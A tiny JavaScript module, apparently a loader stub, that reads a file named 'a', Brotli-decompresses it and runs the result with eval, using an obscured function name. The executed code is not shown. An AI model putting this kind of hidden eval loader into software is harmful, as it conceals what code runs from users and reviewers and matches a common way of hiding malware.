import f from "node:fs";
import { brotliDecompressSync as ffffff } from "node:zlib";
eval(ffffff(f.readFileSync(new URL("./a",import.meta.url))).toString("utf-8").trim());
